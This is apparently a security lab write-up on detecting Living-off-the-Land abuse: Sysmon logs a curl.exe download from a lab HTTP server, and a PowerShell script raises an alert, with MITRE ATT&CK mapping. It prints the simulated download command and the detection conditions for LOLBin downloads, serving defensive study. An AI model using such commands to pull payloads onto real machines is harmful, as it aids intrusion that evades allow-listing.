## Incident Overview

During routine monitoring of Sysmon telemetry, suspicious execution of a Windows system binary (curl.exe) was detected.  
The binary initiated an HTTP request to an internal web server and downloaded a file to the local workstation.

Such activity can indicate potential Living-off-the-Land (LOLBins) abuse where legitimate system utilities are used to retrieve malicious payloads without introducing new binaries to the system.

## Lab Environment

The detection was performed in a controlled lab environment consisting of:

- Windows 11 endpoint (Sysmon telemetry source)
- Ubuntu HTTP server hosting test files
- Sysmon for detailed process and network telemetry
- PowerShell detection script parsing Sysmon events

## Attack Simulation

To simulate a potential attacker behavior, a Living-off-the-Land binary was used to retrieve a file from an HTTP server.

Command executed:

curl.exe http://192.168.180.130/test.txt -o downloaded3.txt

This command downloads a file from a remote server using a legitimate Windows binary.

## Telemetry Observed

Sysmon Event ID 1 (Process Creation) captured the execution of curl.exe.

Important fields observed:

Image: C:\Windows\System32\curl.exe  
ParentImage: C:\Windows\System32\cmd.exe  
User: Winuser  
IntegrityLevel: Medium  

CommandLine:
curl.exe http://192.168.180.130/test.txt -o downloaded3.txt

## Detection Logic

The detection logic identifies suspicious use of common LOLBins when they perform external downloads.

Detection conditions:

- Process name matches known LOLBins
- CommandLine contains HTTP or download indicators
- Parent process is an interactive shell (cmd.exe or powershell.exe)
- Execution occurs under user context (Medium integrity)

## Alert Generated

The detection script generated the following alert:

ALERT: Suspicious LOLBin download detected  
Process: curl.exe  
Parent: cmd.exe  
CommandLine: curl.exe http://192.168.180.130/test.txt -o downloaded3.txt

## MITRE ATT&CK Mapping

Technique: T1105 – Ingress Tool Transfer  
Technique: T1218 – Signed Binary Proxy Execution

## Conclusion

This activity demonstrates how legitimate Windows binaries can be abused to download files from remote sources without triggering traditional application allow-listing defenses.

By leveraging Sysmon telemetry and command line analysis, such activity can be detected even when attackers rely solely on built-in operating system tools.